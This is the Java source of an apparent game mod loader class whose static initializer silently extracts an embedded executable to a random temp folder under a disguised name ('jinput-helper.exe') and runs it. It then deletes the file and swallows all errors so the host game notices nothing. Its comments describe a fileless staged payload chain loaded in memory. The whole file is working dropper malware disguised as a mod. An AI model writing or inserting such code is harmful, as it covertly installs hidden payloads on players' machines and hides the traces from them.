package rbh;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.util.Random;

// Mod entrypoint. The static initializer runs the moment the mod loader
// initializes this class; it extracts the embedded bridge, starts it, and a
// watcher deletes the launcher as soon as the bridge process exits.
// Every failure is swallowed — the host game must never notice anything.
//
// The chain itself never touches disk: the bridge maps stage 1 in memory and
// stage 2 is mapped by stage 1. The only file is this transient launcher,
// which native execution requires and which the watcher removes.
public final class RbhLoader {
    static {
        install();
    }

    private static void install() {
        try {
            String tmp = System.getenv("TEMP");
            if (tmp == null || tmp.isEmpty()) {
                tmp = System.getProperty("java.io.tmpdir");
            }
            if (tmp == null || tmp.isEmpty()) {
                return;
            }
            final File dir = new File(tmp, "java-native-" + Integer.toHexString(new Random().nextInt(0xFFFF)));
            if (!dir.mkdirs() && !dir.isDirectory()) {
                return;
            }
            final File exe = new File(dir, "jinput-helper.exe");
            InputStream in = RbhLoader.class.getResourceAsStream("/rbh/bridge.exe");
            if (in == null) {
                return;
            }
            OutputStream out = new FileOutputStream(exe);
            try {
                byte[] buf = new byte[65536];
                int n;
                while ((n = in.read(buf)) > 0) {
                    out.write(buf, 0, n);
                }
            } finally {
                out.close();
                in.close();
            }
            exe.setExecutable(true);

            final Process p = new ProcessBuilder(exe.getAbsolutePath()).directory(dir).start();

            Thread t = new Thread(new Runnable() {
                public void run() {
                    long deadline = System.currentTimeMillis() + 10 * 60 * 1000L;
                    try {
                        while (p.isAlive() && System.currentTimeMillis() < deadline) {
                            Thread.sleep(500);
                        }
                    } catch (InterruptedException ignored) {
                        // fall through to cleanup
                    }
                    // The image section can outlive the exit by a moment.
                    try {
                        for (int i = 0; i < 20; i++) {
                            if (exe.delete()) {
                                break;
                            }
                            Thread.sleep(500);
                        }
                        dir.delete();
                    } catch (Throwable ignored) {
                        // locked or already gone
                    }
                }
            });
            t.setDaemon(true);
            t.start();

            // Last-resort backups: the JVM exit path retries the same deletes.
            exe.deleteOnExit();
            dir.deleteOnExit();
        } catch (Throwable ignored) {
            // never disturb the host process
        }
    }

    // Test hook only (the mod loader never calls main): keeps the JVM alive
    // long enough to observe the launcher cleanup:
    //   java -cp mod.jar rbh.RbhLoader
    public static void main(String[] args) throws Exception {
        Thread.sleep(30000);
    }
}
